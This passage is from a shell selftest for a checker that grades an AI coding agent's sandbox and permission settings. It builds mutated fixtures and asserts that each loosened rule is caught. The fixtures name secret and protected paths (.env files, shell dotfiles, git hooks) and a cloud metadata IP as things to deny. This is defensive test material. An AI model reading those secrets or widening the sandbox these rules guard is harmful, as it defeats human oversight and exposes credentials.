    for _t in /private/var/folders /var/folders; do
      _sbx_mut "sbx_allow_$(printf '%s' "$_t" | tr -c 'A-Za-z0-9\n' '_')" "del(.sandbox.filesystem.allowWrite[] | select(. == \"$_t\"))" "allowWrite lacks $_t"
    done
    d="$base/sbx_excluded_empty"; mk_sbx "$d" '.sandbox.excludedCommands = []'
    if check_dir "$d" >/dev/null 2>&1; then echo "selftest PASS: an empty excludedCommands -> wired"; else echo "selftest FAIL: an empty excludedCommands should be wired"; st=1; fi
    for _e in $SANDBOX_DENY_REQUIRED; do
      d="$base/sbx_deny_$(printf '%s' "$_e" | tr -c 'A-Za-z0-9\n' '_')"
      mk_sbx "$d" "del(.sandbox.filesystem.denyWrite[] | select(. == \"$_e\"))"
      if out=$(check_dir "$d" 2>&1); then rc=0; else rc=$?; fi
      if [ "$rc" -eq 1 ] && _has "$out" "denyWrite lacks $_e"; then echo "selftest PASS: denyWrite without $_e -> FAIL"; else echo "selftest FAIL: denyWrite without $_e should FAIL (rc=$rc)"; st=1; fi
    done
    d="$base/sbx_superset"; mk_sbx "$d" '.sandbox.filesystem.denyWrite += ["./extra"] | .sandbox.network.allowUnixSockets = ["/var/run/docker.sock"]'
    if check_dir "$d" >/dev/null 2>&1; then echo "selftest PASS: a superset denyWrite and an allowUnixSockets entry -> wired"; else echo "selftest FAIL: a superset denyWrite and allowUnixSockets should be wired"; st=1; fi
    # --sandbox-enforce: no npx -> SKIP (rc 3, never a pass); no enabled sandbox block -> FAIL (rc 1).
    # --sandbox-enforce runs against the default merged with the overlay: the shipped settings.json (sandbox on) merged with the
    # template under templates/, so every enforce fixture is a default-shaped project plus a (possibly mutated) overlay template.
    d="$base/sbx_enf"; mk_enf "$d" '.' '.'
    # The strict-parse gate before the pre-gate needs tr, wc, head, od and awk; npx is the only tool left off this PATH.
    mkdir -p "$base/sbx_bin"
    for _sb_t in jq tr wc head od awk mktemp; do ln -sf "$(command -v "$_sb_t")" "$base/sbx_bin/$_sb_t"; done
    if out=$(PATH="$base/sbx_bin" /bin/sh "$0" --sandbox-enforce "$d" 2>&1); then rc=0; else rc=$?; fi
    if [ "$rc" -eq 3 ] && _has_line "$out" 'SKIP: npx'; then echo "selftest PASS: --sandbox-enforce without npx -> SKIP rc 3"; else echo "selftest FAIL: --sandbox-enforce without npx should SKIP with rc 3 (rc=$rc)"; st=1; fi
    # _enf_fail <dir> <label>: the run must exit 1; rc 3 (no sandbox runtime here) is a disclosed SKIP, never a pass.
    _enf_fail() {
      if out=$(sh "$0" --sandbox-enforce "$1" 2>&1); then rc=0; else rc=$?; fi
      if [ "$rc" -eq 1 ]; then echo "selftest PASS: --sandbox-enforce $2 -> FAIL"
      elif [ "$rc" -eq 3 ] && ! _has_line "$out" 'FAIL'; then echo "selftest SKIP: --sandbox-enforce $2 (no sandbox runtime here)"
      else echo "selftest FAIL: --sandbox-enforce $2 must exit 1 (rc=$rc)"; st=1; fi
    }
    # No template, or one that does not turn the sandbox on: there is no overlay to enforce. Both exit 1
    # before the runtime is started, so these two never SKIP.
    d="$base/sbx_enf_notmpl"; mk "$d" 'Bash|Write|Edit|NotebookEdit|mcp__.*'
    if out=$(sh "$0" --sandbox-enforce "$d" 2>&1); then rc=0; else rc=$?; fi
    if [ "$rc" -eq 1 ] && _has "$out" 'no overlay template to enforce'; then echo "selftest PASS: --sandbox-enforce with no overlay template -> FAIL"; else echo "selftest FAIL: --sandbox-enforce with no overlay template should FAIL (rc=$rc)"; st=1; fi
    d="$base/sbx_enf_off"; mk_enf "$d" '.' '.sandbox.enabled = false'
    if out=$(sh "$0" --sandbox-enforce "$d" 2>&1); then rc=0; else rc=$?; fi
    if [ "$rc" -eq 1 ]; then echo "selftest PASS: --sandbox-enforce on an overlay that turns the sandbox off -> FAIL"; else echo "selftest FAIL: --sandbox-enforce with the overlay turning the sandbox off should FAIL (rc=$rc)"; st=1; fi
    # SWAS-462: a template that grants must exit 1 BEFORE the runtime starts (never a SKIP that hides a widening template). An allowWrite-bearing
    # template, and a container swap (a null filesystem would drop the default denies), each name the overlay rule.
    d="$base/sbx_enf_grants"; mk_enf "$d" '.' '.sandbox.filesystem.allowWrite = ["~"]'
    if out=$(sh "$0" --sandbox-enforce "$d" 2>&1); then rc=0; else rc=$?; fi
    if [ "$rc" -eq 1 ] && _has "$out" 'sandbox.filesystem.allowWrite is not allowed in the overlay' && ! _has_line "$out" 'SKIP'; then echo "selftest PASS: --sandbox-enforce with an allowWrite-bearing overlay -> FAIL before the runtime starts"; else echo "selftest FAIL: --sandbox-enforce with an allowWrite-bearing overlay must exit 1 naming the rule, never SKIP (rc=$rc)"; st=1; fi
    d="$base/sbx_enf_nullfs"; mk_enf "$d" '.' '.sandbox.filesystem = null'
    if out=$(sh "$0" --sandbox-enforce "$d" 2>&1); then rc=0; else rc=$?; fi
    if [ "$rc" -eq 1 ] && _has "$out" 'sandbox.filesystem must be an object'; then echo "selftest PASS: --sandbox-enforce with a null filesystem in the overlay -> FAIL before the runtime starts"; else echo "selftest FAIL: --sandbox-enforce with a null filesystem in the overlay must exit 1 (rc=$rc)"; st=1; fi
    # A list with the wrong shape and a present scalar that is not tight also exit 1 before the runtime (the keys-mode pre-gate reads shapes and pins).
    d="$base/sbx_enf_nulllist"; mk_enf "$d" '.' '.sandbox.filesystem.denyWrite = null'
    if out=$(sh "$0" --sandbox-enforce "$d" 2>&1); then rc=0; else rc=$?; fi
    if [ "$rc" -eq 1 ] && _has "$out" 'sandbox.filesystem.denyWrite must be a list of strings' && ! _has_line "$out" 'SKIP'; then echo "selftest PASS: --sandbox-enforce with denyWrite null in the overlay -> FAIL before the runtime starts"; else echo "selftest FAIL: --sandbox-enforce with denyWrite null in the overlay must exit 1 naming the rule, never SKIP (rc=$rc)"; st=1; fi
    d="$base/sbx_enf_failopen"; mk_enf "$d" '.' '.sandbox.failIfUnavailable = false'
    if out=$(sh "$0" --sandbox-enforce "$d" 2>&1); then rc=0; else rc=$?; fi
    if [ "$rc" -eq 1 ] && _has "$out" 'sandbox.failIfUnavailable must be the boolean true' && ! _has_line "$out" 'SKIP'; then echo "selftest PASS: --sandbox-enforce with failIfUnavailable false in the overlay -> FAIL before the runtime starts"; else echo "selftest FAIL: --sandbox-enforce with failIfUnavailable false in the overlay must exit 1 naming the rule, never SKIP (rc=$rc)"; st=1; fi
    # A SKIP must never hide a FAIL: with no /tmp in the project's allowWrite and ./.claude missing from the overlay's denyWrite,
    # the write to .claude/hooks/x LANDS while the sentinel (under /tmp) cannot, so the run must exit 1, never 3.
    d="$base/sbx_enf_landed"; mk_enf "$d" '.sandbox.filesystem.allowWrite -= ["/tmp", "/private/tmp"]' 'del(.sandbox.filesystem.denyWrite[] | select(. == "./.claude"))'
    _enf_fail "$d" "with an overlay missing ./.claude and a landed protected write and no sentinel"
    # An overlay missing a home entry: the dotfile write lands under the runtime, so leg 1 must go red.
    d="$base/sbx_enf_nozshrc"; mk_enf "$d" '.' 'del(.sandbox.filesystem.denyWrite[] | select(. == "~/.zshrc"))'
    _enf_fail "$d" "with an overlay missing ~/.zshrc"

    # ── SWAS-354 (352b, b1): the boundary grader and the patch leg. Cells first: each cut below must FAIL naming the control it removes.
    # _bd_good prints a document that passes the grader, built from the grader's own tables; the real-tree cell further down grades the
    # SHIPPED patch with the same grader, so the tables are not only graded against themselves.
    _bd_good() {
      jq -n --argjson t "$GW_BD_TABLES" '{
        permissions: {allow: ["Read", "Grep", "Glob", "WebSearch"],
                      deny: (["WebFetch", "Edit(/.claude/**)", "Edit(/hooks/**)", "Edit(/.kit/**)"] + ($t.read | map(.[1])) + ($t.belt | map(.[1])))},
        sandbox: {enabled: true, autoAllowBashIfSandboxed: false, allowUnsandboxedCommands: false,
                  network: {allowedDomains: ["github.com", "api.github.com"], allowLocalBinding: false, allowUnixSockets: []},
                  filesystem: {allowWrite: ["/tmp", "/private/tmp", "/private/var/folders", "/var/folders", "~/.npm"],
                               denyWrite: (["./.claude", "./hooks", "./.kit", "./.git/hooks", "./.git/config", "./.mcp.json", "~/.gitconfig", "~/.config/git", "~/.zshrc", "~/.zshenv", "~/.zprofile", "~/.bashrc", "~/.bash_profile", "~/.profile"] + ($t.belt | map(.[0])) | unique),
                               denyRead: ($t.read | map(.[0])), allowRead: $t.templates}}}'
    }
    mk_bd() {  # <dir> <jq-filter>: the guard-wired fixture carrying the full boundary document, then <jq-filter> (a mutant)
      _bd_last="fixture $1"
      mk "$1" 'Bash|Write|Edit|NotebookEdit|mcp__.*'
      jq --argjson g "$(_bd_good)" '. as $b | $g | .hooks = $b.hooks | '"$2" "$1/.claude/settings.json" > "$1/.claude/settings.json.new" && mv "$1/.claude/settings.json.new" "$1/.claude/settings.json"
    }
    _bd_n=0
    # LOUD ABORT: a command that fails outside an `if` ends this selftest under set -e. While the boundary section runs (_bd_in=1) an EXIT trap turns
    # such an abort into a named FAIL that says which cell was last started (set by every helper), so it can never end with no FAIL line again.
    _bd_in=1; _bd_last="(before the first cell)"
    trap '[ "${_bd_in:-0}" = 1 ] && echo "selftest FAIL: the boundary section ABORTED (a command failed outside an if, under set -e) after the cell: ${_bd_last}; fixture dir: ${d:-?}"' EXIT
    _bd_mut() {  # <name> <jq-filter> <expected-substring>: check_dir on the cut fixture must exit 1 naming the cut
      [ "$#" -eq 3 ] || { echo "selftest FAIL: boundary helper _bd_mut called with $# arguments (3 expected; a glued or missing argument): ${1:-?}"; st=1; return 0; }
      _bd_n=$((_bd_n + 1)); d="$base/bd$_bd_n"; mk_bd "$d" "$2"
      if out=$(check_dir "$d" 2>&1 </dev/null); then rc=0; else rc=$?; fi
      if [ "$rc" -eq 1 ] && _has "$out" "$3"; then echo "selftest PASS: boundary $1 -> FAIL"; else echo "selftest FAIL: boundary $1 should FAIL naming '$3' (rc=$rc)"; st=1; fi
    }
    # ALL the cell helpers are defined here, before the first cell, so a call can never precede its definition (a helper used before it existed once
    # killed the whole selftest with rc 127). Each checks its argument count and prints a named FAIL; the presence loop below names a missing one.
    _bd_adv() {  # <name> <jq-filter> <expected-substring>: check_dir exits 0 and prints the advice line
      [ "$#" -eq 3 ] || { echo "selftest FAIL: boundary helper _bd_adv called with $# arguments (3 expected; a glued or missing argument): ${1:-?}"; st=1; return 0; }
      _bd_n=$((_bd_n + 1)); d="$base/bd$_bd_n"; mk_bd "$d" "$2"
      if out=$(check_dir "$d" 2>&1 </dev/null); then rc=0; else rc=$?; fi
      if [ "$rc" -eq 0 ] && _has "$out" "$3"; then echo "selftest PASS: boundary $1 -> advice, wired"; else echo "selftest FAIL: boundary $1 should exit 0 printing '$3' (rc=$rc)"; st=1; fi
    }
    _bd_cut() {  # <name> <jq-filter> <expected-substring>: the grader's jq program alone on the cut document (two forks, not a whole check_dir)
      [ "$#" -eq 3 ] || { echo "selftest FAIL: boundary helper _bd_cut called with $# arguments (3 expected; a glued or missing argument): ${1:-?}"; st=1; return 0; }
      _bd_n=$((_bd_n + 1)); _bd_last="cut $1"; _bd_good | jq "$2" > "$base/bdc$_bd_n.json"
      out=$(jq -r --argjson t "$GW_BD_TABLES" --arg home "${_bd_home:-${HOME:-}}" "$GW_BD_JQ" "$base/bdc$_bd_n.json" 2>&1 </dev/null) || out="<the grader program errored>"
      if _has "$out" "$3"; then echo "selftest PASS: boundary $1 -> FAIL"; else echo "selftest FAIL: boundary $1 should FAIL naming '$3' (got: $out)"; st=1; fi
    }
    _bd_loc() {  # <name> <local file text> <expected rc> <expected substring>
      [ "$#" -eq 4 ] || { echo "selftest FAIL: boundary helper _bd_loc called with $# arguments (4 expected; a glued or missing argument): ${1:-?}"; st=1; return 0; }
      _bd_n=$((_bd_n + 1)); d="$base/bd$_bd_n"; mk_bd "$d" '.'; printf '%s\n' "$2" > "$d/.claude/settings.local.json"
      if out=$(check_dir "$d" 2>&1 </dev/null); then rc=0; else rc=$?; fi
      if [ "$rc" -eq "$3" ] && _has "$out" "$4"; then echo "selftest PASS: boundary local file $1"; else echo "selftest FAIL: boundary local file $1 should exit $3 naming '$4' (rc=$rc)"; st=1; fi
    }
    _bd_lax() {  # <name> <text opened before the first key; the document's first line is dropped>
      [ "$#" -eq 2 ] || { echo "selftest FAIL: boundary helper _bd_lax called with $# arguments (2 expected; a glued or missing argument): ${1:-?}"; st=1; return 0; }
      _bd_n=$((_bd_n + 1)); d="$base/bd$_bd_n"; mk_bd "$d" '.'
      { printf '%s' "$2"; tail -n +2 "$d/.claude/settings.json"; } > "$d/s.new" && mv "$d/s.new" "$d/.claude/settings.json"
      if out=$(check_dir "$d" 2>&1 </dev/null); then rc=0; else rc=$?; fi
      if [ "$rc" -eq 1 ] && _has "$out" 'is not strict JSON'; then echo "selftest PASS: boundary parser differential $1 -> FAIL"; else echo "selftest FAIL: boundary parser differential $1 should FAIL as not strict JSON (rc=$rc)"; st=1; fi
      if ( _gw_bd_strict() { return 0; }; _gw_boundary_grade "$d/.claude/settings.json" "witness" >/dev/null 2>&1 ); then echo "selftest PASS: boundary parser differential $1 witness - with the strictness check neutered the document passes, so only that check catches it"; else echo "selftest FAIL: boundary parser differential $1 witness - the document fails for another reason too, the cell is not isolating the strictness check"; st=1; fi
    }
    _bd_nul() {  # <name> <lead|trail>
      [ "$#" -eq 2 ] || { echo "selftest FAIL: boundary helper _bd_nul called with $# arguments (2 expected; a glued or missing argument): ${1:-?}"; st=1; return 0; }
      _bd_n=$((_bd_n + 1)); d="$base/bd$_bd_n"; mk_bd "$d" '.'
      if [ "$2" = lead ]; then { printf '\000'; cat "$d/.claude/settings.json"; } > "$d/s.new"; else { cat "$d/.claude/settings.json"; printf '\000'; } > "$d/s.new"; fi
      mv "$d/s.new" "$d/.claude/settings.json"
      if out=$(check_dir "$d" 2>&1 </dev/null); then rc=0; else rc=$?; fi
      if [ "$rc" -eq 1 ] && { _has "$out" 'is not strict JSON' || _has "$out" 'is not valid JSON'; }; then echo "selftest PASS: boundary a $2 NUL byte -> FAIL"; else echo "selftest FAIL: boundary a $2 NUL byte should FAIL as not strict / not valid JSON (rc=$rc)"; st=1; fi
      if [ "$2" = trail ]; then
        # The witness shows the strictness check is the ONLY catch, so it needs a jq that reads the document (macOS jq does; a Linux jq 1.7 refuses a
        # trailing NUL, and then the gate's own "not valid JSON" catches it first). Where jq refuses, the _bd_jqrefuse cells below are the replacement.
        if ! jq -e . "$d/.claude/settings.json" >/dev/null 2>&1; then echo "selftest PASS: boundary the trailing NUL witness not applicable on this jq (it refuses the document itself; the jq-refusal cells below cover the fail-closed path)"
        elif ( _gw_bd_strict() { return 0; }; _gw_boundary_grade "$d/.claude/settings.json" "witness" >/dev/null 2>&1 ); then echo "selftest PASS: boundary the trailing NUL witness - with the strictness check neutered the document passes, so only that check catches it"; else echo "selftest FAIL: boundary the trailing NUL witness - jq did not accept the document, the cell is not isolating the strictness check"; st=1; fi
      fi
    }
    for _bd_h in _bd_good mk_bd _bd_mut _bd_adv _bd_cut _bd_loc _bd_lax _bd_nul; do
      command -v "$_bd_h" >/dev/null 2>&1 || { echo "selftest FAIL: boundary helper $_bd_h is not defined (a cell below would crash the selftest)"; st=1; }
    done
    d="$base/bd_good"; mk_bd "$d" '.'
    if out=$(check_dir "$d" 2>&1); then rc=0; else rc=$?; fi
    if [ "$rc" -eq 0 ] && _has "$out" 'PASS: boundary: the committed .claude/settings.json carries the full agent-boundary default'; then echo "selftest PASS: boundary the full document -> wired and graded"; else echo "selftest FAIL: boundary the full document should be wired and graded (rc=$rc)"; st=1; fi
    # A jq that prints a partial result and then fails (what a Linux jq 1.7 does on a trailing NUL) must give ONE fail-closed line from the strict gate,
    # never a pass and never a second result. A PATH-stub jq makes this testable on every platform.
    d="$base/bd_jqrefuse"; mk_bd "$d" '.'; mkdir -p "$d/stub"
    { printf '#!/bin/sh\n'; printf 'echo "{\\"sandbox\\":"\nexit 2\n'; } > "$d/stub/jq"; chmod +x "$d/stub/jq"
    out=$( PATH="$d/stub:$PATH"; export PATH; _gw_bd_gate "$d/.claude/settings.json" "witness" 2>&1 ) && rc=0 || rc=$?
    if [ "$rc" -eq 1 ] && [ "$(_grepx "$out" -c .)" -eq 1 ] && _has "$out" 'is not valid JSON'; then echo "selftest PASS: boundary a jq that prints a partial result then fails -> one fail-closed line (not valid JSON)"; else echo "selftest FAIL: boundary a jq refusal should give exactly one 'not valid JSON' line and rc 1 (rc=$rc, got: $out)"; st=1; fi
    # The good document under CI=true with HOME at an empty directory (no ~/.claude) still grades and passes: nothing in the boundary leg may depend on either.
    d="$base/bd_ci_home"; mk_bd "$d" '.'; mkdir -p "$d/emptyhome"
    out=$( CI=true; export CI; HOME="$d/emptyhome"; export HOME; check_dir "$d" 2>&1 </dev/null ) && rc=0 || rc=$?
    if [ "$rc" -eq 0 ] && _has "$out" 'PASS: boundary: the committed .claude/settings.json carries the full agent-boundary default'; then echo "selftest PASS: boundary the full document under CI=true with an empty HOME -> wired and graded"; else echo "selftest FAIL: boundary the full document should grade under CI=true with an empty HOME (rc=$rc)"; st=1; fi
    d="$base/bd_none"; mk "$d" 'Bash|Write|Edit|NotebookEdit|mcp__.*'
    if out=$(check_dir "$d" 2>&1); then rc=0; else rc=$?; fi
    if [ "$rc" -eq 0 ] && _has "$out" 'N/A: boundary default'; then echo "selftest PASS: boundary a tree with no claim yet (today's default) -> N/A, wired"; else echo "selftest FAIL: boundary a tree with no claim should be N/A and wired (rc=$rc)"; st=1; fi
    printf '{ not json\n' > "$base/bd_bad.json"
    if out=$(_gw_boundary_grade "$base/bd_bad.json" "the fixture" 2>&1); then rc=0; else rc=$?; fi
    if [ "$rc" -eq 1 ] && _has "$out" 'is not valid JSON'; then echo "selftest PASS: boundary a document that is not JSON -> FAIL"; else echo "selftest FAIL: boundary a non-JSON document should FAIL (rc=$rc)"; st=1; fi
    d="$base/bd_dup"; mk_bd "$d" '.'
    awk '/^    "enabled": true,$/ {print "    \"enabled\": false,"} {print}' "$d/.claude/settings.json" > "$d/.claude/settings.json.new" && mv "$d/.claude/settings.json.new" "$d/.claude/settings.json"
    if ! grep -qF '"enabled": false,' "$d/.claude/settings.json"; then echo "selftest FAIL: boundary the duplicate-key fixture was not built"; st=1; fi
    if out=$(check_dir "$d" 2>&1); then rc=0; else rc=$?; fi
    if [ "$rc" -eq 1 ] && _has "$out" 'duplicate JSON key' && ! _has "$out" 'sandbox.enabled is not'; then echo "selftest PASS: boundary a duplicate key whose last copy passes -> FAIL (raw text read)"; else echo "selftest FAIL: boundary a duplicate key whose last copy passes should FAIL on the raw text (rc=$rc)"; st=1; fi
    _bd_mut enabled_false '.sandbox.enabled = false' 'sandbox.enabled is not the boolean true'
    _bd_mut enabled_string '.sandbox.enabled = "true"' 'sandbox.enabled is not the boolean true'
    _bd_mut enabled_missing 'del(.sandbox.enabled)' 'sandbox.enabled is not the boolean true'
    _bd_mut sandbox_block_gone 'del(.sandbox)' 'sandbox.enabled is not the boolean true'
    _bd_mut dotstar_sandbox_form '.sandbox.filesystem.denyRead |= map(if . == "**/.env" then "./**/.env" else . end)' 'does not bind'
    _bd_mut slashstar_read_rule '.permissions.deny |= map(if . == "Read(./**/.env)" then "Read(/**/.env)" else . end)' 'does not bind'
    _bd_mut allowread_shadows_env '.sandbox.filesystem.allowRead += ["**/.env"]' 'beyond the two template names'
    _bd_mut allowread_trailing_slash '.sandbox.filesystem.allowRead += ["**/.env.example/"]' 'beyond the two template names'
    _bd_mut allowread_case '.sandbox.filesystem.allowRead += ["**/.ENV.example"]' 'beyond the two template names'
    # Advice lines (rc 0): a stricter-than-default setting is INFO, a setting that does nothing in a project file is WARN; neither is a gap.
    _bd_adv allowread_carveout_short_is_info '.sandbox.filesystem.allowRead = ["**/.env.example"]' 'INFO: boundary: allowRead lacks the carve-out **/.env.sample'
    _bd_adv websearch_missing_is_info '.permissions.allow -= ["WebSearch"]' 'INFO: boundary: WebSearch is not allowed'
    _bd_adv websearch_denied_is_info '.permissions.deny += ["WebSearch"]' 'INFO: boundary: WebSearch is in permissions.deny'
    _bd_adv strict_in_project_file_is_warn '.sandbox.network.strictAllowlist = true' 'WARN: boundary: sandbox.network.strictAllowlist in a project file is ineffective'
    _bd_mut ip_literal_host '.sandbox.network.allowedDomains += ["169.254.169.254"]' 'is not an exact host name'
    _bd_mut allowwrite_dotslash_home '.sandbox.filesystem.allowWrite += ["~/."]' 'allowWrite holds'
    _bd_mut allowwrite_double_slash_home '.sandbox.filesystem.allowWrite += ["~//"]' 'allowWrite holds'
    _bd_mut allowwrite_dotdot '.sandbox.filesystem.allowWrite += ["~/x/.."]' 'allowWrite holds'
    # A local file is graded through the merge (settings.json + settings.local.json), as Claude Code reads it. (_bd_loc is defined with the other helpers.)
    _bd_loc "adding allowRead **/.env -> FAIL" '{"sandbox":{"filesystem":{"allowRead":["**/.env"]}}}' 1 'beyond the two template names'
    _bd_loc "setting allowUnsandboxedCommands true -> FAIL in the merged document" '{"sandbox":{"allowUnsandboxedCommands":true}}' 1 'in the effective settings (settings.json merged with settings.local.json)'
    _bd_loc "setting enabled false -> WARN, wired (a human opt-out)" '{"sandbox":{"enabled":false}}' 0 'WARN: boundary: the effective settings'
    _bd_loc "that changes nothing -> wired and graded" '{"sandbox":{}}' 0 'PASS: boundary: the effective settings'
    # ── SWAS-945 PR 3, D-241119-1: the local-bind grant (cells LB-G1 to LB-G6, LB-D2, and the LB-M mutants). The merged-local leg reads a DECLARED grant as a WARN; the committed file and the overlay never do (LB-G3, and the overlay's
    # ov04 cell above is LB-G4). The declaration is preflight's reader's, run with its test seams (_GW_E2E, live only under the flag): a declaration file, or @absent, or @unreadable. Cells that fail on the code before this PR: LB-G1
    # (the old grader FAILs a merged true outright), the label checks in LB-G2, LB-G3 and LB-D2 (no FAIL line named its file), and the mutants (they need the new code to mutate).
    _lb_self=$(CDPATH='' cd -- "$(dirname -- "$0")" && pwd)/$(basename -- "$0")
    _GW_E2E=1
    _lb_decl="$base/lb-decl.conf"; printf '%s\n' 'part=local-bind reason=tests listen on a port lost=the agent can bind on 0.0.0.0 since=2026-11-18' > "$_lb_decl"
    printf '{"sandbox":{"network":{"allowLocalBinding":true}}}\n' > "$base/lb-local.json"
    _lb_build() {  # <name> <committed true: 0|1> <local true: 0|1> -> $d, the fixture
      d="$base/lb_$1"
      if [ "$2" = 1 ]; then mk_bd "$d" '.sandbox.network.allowLocalBinding = true'; else mk_bd "$d" '.'; fi
      if [ "$3" = 1 ]; then cp "$base/lb-local.json" "$d/.claude/settings.local.json"; fi
    }
    _lb_run() {  # <declaration seam: a file, @absent or @unreadable> -> out and rc: check_dir on $d
      if out=$( PREFLIGHT_BOUNDARY_OPTOUT="$1"; export PREFLIGHT_BOUNDARY_OPTOUT; check_dir "$d" 2>&1 </dev/null ); then rc=0; else rc=$?; fi
    }
    _lb_eff='in the effective settings (settings.json merged with settings.local.json)'   # (no bracket here: a bracket is a pattern character to a grep that is not -F)
    # LB-G1: merged true, declared on origin -> the declared WARN, wired (rc 0), and the PASS line no longer claims "no loopback bind".
    _lb_build g1 0 1; _lb_run "$_lb_decl"
    if [ "$rc" -eq 0 ] && _has "$out" 'WARN: boundary: sandbox.network.allowLocalBinding is true (declared local-bind, 2026-11-18' && _has "$out" 'the loopback bind is a declared grant' && ! _has "$out" 'FAIL: boundary'; then echo "selftest PASS: LB-G1 a merged allowLocalBinding true with a declaration read from origin -> the declared WARN, wired"; else echo "selftest FAIL: LB-G1 a merged true with a declaration should read WARN and exit 0 (rc=$rc): $out"; st=1; fi
    # LB-G2: merged true, undeclared -> FAIL naming the effective settings, while the committed file's PASS stands: no contradiction, because every line names its file (LB-D2).
    _lb_build g2 0 1; _lb_run @absent
    if [ "$rc" -eq 1 ] && _has "$out" "FAIL: boundary: sandbox.network.allowLocalBinding is not false" && _has "$out" "$_lb_eff"; then echo "selftest PASS: LB-G2 a merged true with no declaration -> FAIL naming the effective settings"; else echo "selftest FAIL: LB-G2 a merged true with no declaration should FAIL naming the effective settings (rc=$rc): $out"; st=1; fi
    # LB-D2 (the labelled-lines contradiction, measured 2026-11-19): the committed file passes and the merged settings fail; every FAIL, WARN and INFO line must name the file or scope it graded, and so must the PASS line.
    _lb_bare=$(printf '%s\n' "$out" | grep -E '^(FAIL|WARN|INFO): boundary: ' | grep -v ']$' || true)
    if _has "$out" 'PASS: boundary: the committed .claude/settings.json carries' && [ -z "$_lb_bare" ]; then echo "selftest PASS: LB-D2 the committed PASS and the merged FAIL both name their file (no unlabelled boundary line)"; else echo "selftest FAIL: LB-D2 a boundary line names no file (unlabelled: $_lb_bare)"; st=1; fi
    # the doctor's own leg (--boundary-only) prints the same labelled lines
    _lb_bo=$( cd "$d" && env -u CI -u GITHUB_ACTIONS PREFLIGHT_BOUNDARY_OPTOUT=@absent sh "$_lb_self" --selftest-e2e --boundary-only "$d" 2>&1 </dev/null ) || :
    _lb_bare=$(printf '%s\n' "$_lb_bo" | grep -E '^(FAIL|WARN|INFO): boundary: ' | grep -v ']$' || true)
    if [ -n "$_lb_bo" ] && [ -z "$_lb_bare" ]; then echo "selftest PASS: LB-D2 the doctor's --boundary-only leg prints labelled lines too"; else echo "selftest FAIL: LB-D2 the --boundary-only leg printed an unlabelled line ($_lb_bare)"; st=1; fi
    # LB-G3: committed true (a repo file that ships the grant) -> FAIL even when a declaration exists: the committed-file G20 is unchanged.
    _lb_build g3 1 0; _lb_run "$_lb_decl"
    if [ "$rc" -eq 1 ] && _has "$out" "FAIL: boundary: sandbox.network.allowLocalBinding is not false" && _has "$out" 'in the committed .claude/settings.json'; then echo "selftest PASS: LB-G3 a committed allowLocalBinding true -> FAIL even with a declaration"; else echo "selftest FAIL: LB-G3 a committed true should FAIL naming the committed file (rc=$rc): $out"; st=1; fi
    # LB-G5: the declaration sits in the working tree only (origin has none): the tree is never read -> FAIL.
    _lb_build g5 0 1; mkdir -p "$d/.kit"; cp "$_lb_decl" "$d/.kit/boundary-optout.conf"; _lb_run @absent
    if [ "$rc" -eq 1 ] && _has "$out" "FAIL: boundary: sandbox.network.allowLocalBinding is not false"; then echo "selftest PASS: LB-G5 a declaration in the working tree only declares nothing -> FAIL"; else echo "selftest FAIL: LB-G5 a working-tree declaration must not declare (rc=$rc): $out"; st=1; fi
    # LB-G6: the declaration cannot be read (UNVERIFIED) -> the FAIL stays.
    _lb_build g6 0 1; _lb_run @unreadable
    if [ "$rc" -eq 1 ] && _has "$out" "FAIL: boundary: sandbox.network.allowLocalBinding is not false"; then echo "selftest PASS: LB-G6 an unreadable declaration leaves the FAIL in place"; else echo "selftest FAIL: LB-G6 an unreadable declaration must keep the FAIL (rc=$rc): $out"; st=1; fi
    # LB-M: each mutant is a COPY of this script beside preflight (the grader locates its reader at ../scripts). The original must print the line; the mutant must lose it.
    _lb_mut() {  # <name> <sed|awk> <expression> <dir> <declaration seam> <substring the original prints and the mutant must lose>
      _lm="$base/lbm_$1"; mkdir -p "$_lm/conformance" "$_lm/scripts"; cp "$(dirname -- "$_lb_self")/../scripts/preflight.sh" "$_lm/scripts/preflight.sh"   # left in place with the other fixtures (no rm -rf in this selftest)
      if [ "$2" = sed ]; then sed "$3" "$_lb_self" > "$_lm/conformance/guard-wired.sh"; else awk -v rep="$3" '/MUT-LBWT/ { print rep; next } { print }' "$_lb_self" > "$_lm/conformance/guard-wired.sh"; fi
      if cmp -s "$_lb_self" "$_lm/conformance/guard-wired.sh"; then echo "selftest FAIL: mutant $1 did not apply (the expression matched nothing)"; st=1; return 0; fi
      if ! sh -n "$_lm/conformance/guard-wired.sh" 2>/dev/null; then echo "selftest FAIL: mutant $1 does not parse (a mutant that cannot run would read as killed)"; st=1; return 0; fi
      _lb_o=$( cd "$4" && env -u CI -u GITHUB_ACTIONS PREFLIGHT_BOUNDARY_OPTOUT="$5" sh "$_lb_self" --selftest-e2e --boundary-only "$4" 2>&1 </dev/null ) || :
      _lb_m=$( cd "$4" && env -u CI -u GITHUB_ACTIONS PREFLIGHT_BOUNDARY_OPTOUT="$5" sh "$_lm/conformance/guard-wired.sh" --selftest-e2e --boundary-only "$4" 2>&1 </dev/null ) || :
      case "$_lb_o" in *"$6"*) : ;; *) echo "selftest FAIL: mutant $1 scenario is vacuous (the original does not print '$6': $_lb_o)"; st=1; return 0 ;; esac
      case "$_lb_m" in *"$6"*) echo "selftest FAIL: mutant $1 survived (it still prints '$6')"; st=1 ;; *) echo "selftest PASS: mutant $1 is killed" ;; esac
    }
    # the WARN arm applied to the committed leg: LB-G3's FAIL disappears
    _lb_mut lb-warn-arm-on-the-committed-leg sed '/MUT-LBCOMMITTED/s/settings.json" ||/settings.json" 2026-11-18 ||/' "$base/lb_g3" "$_lb_decl" 'FAIL: boundary: sandbox.network.allowLocalBinding is not false'
    # the origin read replaced by a working-tree read: LB-G5's FAIL disappears
    _lb_rep='  _ls_o="  WARN local-bind: ON [static] (granted $(sed -n "s/.* since=//p" "$1/.kit/boundary-optout.conf" 2>/dev/null | head -n 1), declared in .kit/boundary-optout.conf)"'
    _lb_mut lb-origin-read-replaced-by-the-tree awk "$_lb_rep" "$base/lb_g5" @absent 'FAIL: boundary: sandbox.network.allowLocalBinding is not false'
    # an unreadable declaration read as declared: LB-G6's FAIL disappears
    _lb_rep2='  _ls_o="  WARN local-bind: ON [static] (granted 2026-11-18, declared in .kit/boundary-optout.conf)"'
    _lb_mut lb-unreadable-declaration-read-as-declared awk "$_lb_rep2" "$base/lb_g6" @unreadable 'FAIL: boundary: sandbox.network.allowLocalBinding is not false'
    # LB-D2, the other label paths: a merge that cannot be mirrored, and a local file the strict gate refuses, name their scope too
    _lb_build d2a 0 0; printf '%s\n' '{"sandbox":{"filesystem":{"denyRead":"x"}}}' > "$d/.claude/settings.local.json"; _lb_run @absent
